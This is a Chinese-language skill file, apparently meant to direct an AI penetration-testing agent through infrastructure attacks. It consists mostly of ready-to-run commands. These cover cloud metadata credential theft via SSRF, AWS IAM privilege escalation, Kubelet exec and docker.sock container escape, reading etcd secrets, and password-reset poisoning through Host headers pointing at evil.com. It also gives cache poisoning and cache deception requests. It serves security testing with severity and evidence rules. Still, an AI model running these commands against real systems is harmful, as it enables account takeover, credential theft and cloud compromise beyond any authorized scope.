---
name: web-infra-misconfig-deep
description: 排查基础设施层缺陷时调用：子域接管、云存储/IAM 泄露、K8s/Kubelet 未授权、CI-CD 泄露、Host 头注入、缓存投毒。这些不属于应用代码层，普通 Web 扫描器覆盖不到。
---

# 基础设施配置缺陷深挖

**适用**：目标有云资产、容器环境、CDN、CI/CD 流水线、或需要排查 Host 头/缓存类缺陷。

**为什么单独成 skill**：这些缺陷位于代码之外（DNS、云控制台、K8s、CI、CDN），Web 扫描器扫不到，但危害往往直接到 critical。

---

# 第一部分：子域接管

（详细判定见 `subdomain-takeover-deep`，此处给快速筛查）

```bash
# 批量筛查（subjack 已装）
subfinder -d target.com -silent > /tmp/subs.txt
subjack -w /tmp/subs.txt -t 30 -timeout 30 -ssl -c /opt/tools/subjack/fingerprints.json -v

# nuclei takeover 模板（73 个）
cat /tmp/subs.txt | nuclei -t /root/nuclei-templates/http/takeovers/ -silent

# 手工确认悬空
dnsx -l /tmp/subs.txt -cname -resp -silent | grep -i cname
```

**判定**：必须区分「能接管」（资源名可注册）与「已接管」（实际控制内容）。

---

# 第二部分：云存储与 IAM

## 2.1 公开存储桶

```bash
# cloud_enum（已装，AWS/Azure/GCP 三云）
cloud_enum -k targetcompany -l /tmp/cloud.txt
cloud_enum -k targetcompany -m mutations.txt -b brute.txt

# S3 桶名猜测
for name in target target-backup target-dev target-prod target-assets target-static; do
  aws s3 ls s3://$name --no-sign-request 2>&1 | head -2
  curl -s -o /dev/null -w "$name: %{http_code}\n" "https://$name.s3.amazonaws.com/"
done

# 直接列目录
curl -s "https://BUCKET.s3.amazonaws.com/?list-type=2" | head -20
curl -s "https://BUCKET.s3.amazonaws.com/" | grep -oE '<Key>[^<]+' | head
```

**判定**：能列出对象 / 能下载文件 / 能上传文件（PUT）→ 分别对应 medium / high / critical。

## 2.2 云元数据（需配合 SSRF）

```bash
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
# 需要 IMDSv1；IMDSv2 需要先 PUT 拿 token：
curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"

# 阿里云
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/

# GCP（需 header）
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
-H "Metadata-Flavor: Google"

# Azure（需 header）
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
-H "Metadata: true"
```

## 2.3 云凭据滥用（拿到 AK/SK 后）

```bash
# AWS
aws sts get-caller-identity            # 确认身份
aws iam list-users                     # 列用户
aws iam list-attached-user-policies    # 权限
aws s3 ls                              # 所有桶
aws ec2 describe-instances             # 实例
aws secretsmanager list-secrets        # 密钥库

# 提权（常见路径）
aws iam create-policy --policy-name p --policy-document file://admin.json
aws iam attach-user-policy --user-name self --policy-arn <p>
aws iam create-access-key --user-name admin

# 阿里云（aliyun CLI）
aliyun sts GetCallerIdentity
aliyun ram ListUsers
```

**判定**：能列出云资源 / 能读取敏感数据 / 能创建 IAM 主体 → 对应 severity。

---

# 第三部分：K8s / 容器

## 3.1 Kubelet 未授权（10250/10255）

```bash
# kubeletctl（已装）
kubeletctl -s TARGET scan
kubeletctl -s TARGET pods
kubeletctl -s TARGET exec "id" -p <pod> -c <container>

# 手工
curl -k https://TARGET:10250/pods
curl -k https://TARGET:10250/runningpods/
```

**判定**：能列 pod / 能 exec → critical。

## 3.2 API Server 未授权

```bash
kubectl --server=https://TARGET:6443 --insecure-skip-tls-verify --token="" get pods
kubectl --server=https://TARGET:6443 --insecure-skip-tls-verify get nodes

# 匿名访问测试
curl -k https://TARGET:6443/api/v1/namespaces
curl -k https://TARGET:6443/api/v1/secrets
```

## 3.3 etcd 未授权（2379）

```bash
etcdctl --endpoints=http://TARGET:2379 get / --prefix --keys-only | head
# 能读到 /registry/secrets/ → 包含所有 ServiceAccount token
```

## 3.4 容器逃逸线索（已在容器内时）

```bash
# 检查是否特权容器
cat /proc/1/status | grep CapEff
capsh --decode=$(grep CapEff /proc/1/status | awk '{print $2}')

# docker.sock 挂载
ls -la /var/run/docker.sock
# 存在则可直接控制宿主 docker

# 逃逸手法
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host
# 或 cgroup release_agent、/proc/sys/kernel/core_pattern
```

---

# 第四部分：CI/CD

```bash
# GitHub Actions 泄露（公开仓库）
curl -s "https://api.github.com/repos/ORG/REPO/actions/secrets" # 需权限
# 查 workflow 文件里是否有明文 secret
curl -s "https://raw.githubusercontent.com/ORG/REPO/main/.github/workflows/deploy.yml"

# gitleaks / trufflehog 扫泄露的仓库
git clone --depth 1 https://github.com/ORG/REPO /tmp/repo
gitleaks detect -s /tmp/repo -v
trufflehog filesystem /tmp/repo --only-verified

# Jenkins 未授权
curl -s "http://TARGET:8080/script" | head
curl -s "http://TARGET:8080/manage" 
curl -s "http://TARGET:8080/api/json"

# GitLab 公开
curl -s "http://TARGET/api/v4/projects?per_page=100"
```

**判定**：能执行 Pipeline / 读到凭据 → critical。

---

# 第五部分：Host 头注入

## 5.1 密码重置投毒（最高价值）

```bash
# 正常
curl -s -X POST http://TARGET/api/forgot -d 'email=you@x.com'
# 投毒
curl -s -X POST http://TARGET/api/forgot -d 'email=you@x.com' -H "Host: evil.com"
curl -s -X POST http://TARGET/api/forgot -d 'email=you@x.com' -H "X-Forwarded-Host: evil.com"
curl -s -X POST http://TARGET/api/forgot -d 'email=you@x.com' -H "X-Host: evil.com"
curl -s -X POST http://TARGET/api/forgot -d 'email=you@x.com' -H "X-Forwarded-Server: evil.com"
curl -s -X POST http://TARGET/api/forgot -d 'email=you@x.com' -H "Forwarded: host=evil.com"
```

**判定**：收到的重置邮件里链接指向 `evil.com` → 确认（可劫持任意账号，critical）。

## 5.2 缓存投毒（配合 CDN）

```bash
curl -s "http://TARGET/" -H "X-Forwarded-Host: evil.com" | grep -o 'evil.com'
# 若响应体/头里出现 evil.com 且被 CDN 缓存 → 全站用户受影响

# 检查缓存命中
curl -sI "http://TARGET/?x=1" -H "X-Forwarded-Host: evil.com" | grep -iE 'x-cache|cf-cache|age'
```

## 5.3 其他 Host 头用途

```
① 绕过访问控制（Host 改成 internal 信任的域名）
   curl -H "Host: internal.target.com" http://TARGET/admin

② 密码重置链接投毒（上面）
③ 缓存键污染 → 投毒
④ SSRF 白名单绕过
```

---

# 第六部分：缓存欺骗（Web Cache Deception）

```bash
# 原理：让 CDN 缓存用户的私有页面
# 请求 /account 是私有的，但 /account/x.css 会被当静态缓存
curl -sI "http://TARGET/account/xyz.css" -H "Cookie: session=USER_SESSION"
curl -sI "http://TARGET/account/xyz.css" -H "Cookie: session=USER_SESSION" | grep -iE 'x-cache|age|content-type'

# 若第二次无 Cookie 也能拿到用户数据 → 缓存欺骗
curl -s "http://TARGET/account/xyz.css" | grep -i 'user\|email\|balance'
```

**判定**：无 Cookie 请求拿到带用户数据的响应 → 确认。

---

# 第七部分：取证与写回

```
vulnclass:
  takeover      → 子域接管
  cloud         → 云配置泄露
  k8s           → K8s/容器缺陷
  cicd          → CI/CD 泄露
  host-header   → Host 头注入
  cache         → 缓存问题

severity:
  critical → 已接管子域、拿到云 AK/SK 且可提权、K8s 可 exec、能重置任意密码
  high     → 云存储可读敏感数据、Host 头投毒成功、CI 凭据泄露
  medium   → 桶可列但内容不敏感、K8s 可列不可操作
  low      → 仅配置不规范无实际影响
```

**证据要求**：
```
子域接管：baseline（NoSuchBucket）+ proof（已控制内容的访问结果）
云存储：proof（列出对象列表 / 下载的文件内容片段）
Host 投毒：proof（收到的邮件原文含 evil.com 链接）
     注意：需要真实收到邮件，不能只看到响应 200
K8s：proof（kubectl/kubeletctl 的输出）
```

排除时：
```
record_fact(
  summary="<目标> 基础设施层未发现缺陷",
  detail="subjack+nuclei takeover 73 模板扫 128 个子域无命中；cloud_enum 扫 target 关键词无公开桶；10250/6443/2379 端口不可达；Host 头 5 种变体投毒后邮件链接未变；缓存测试 x-cache 未命中",
  confidence="observed"
)
```

---

# 第八部分：完成定义

- [ ] 子域：subjack + nuclei takeover 模板都跑过
- [ ] 云：cloud_enum 跑过，S3 桶名猜测试过，元数据路径已备好（有 SSRF 时用）
- [ ] K8s：10250 / 6443 / 2379 端口探测过
- [ ] CI：公开仓库 secret 扫描（gitleaks/trufflehog）
- [ ] Host 头：5 种变体都试，且**确认邮件链接实际变化**
- [ ] 缓存：Web Cache Deception 试过（需同源，用自己账号）
- [ ] 确认 → finding 带 baseline+proof
- [ ] 排除 → fact 列明每类试过的检测项
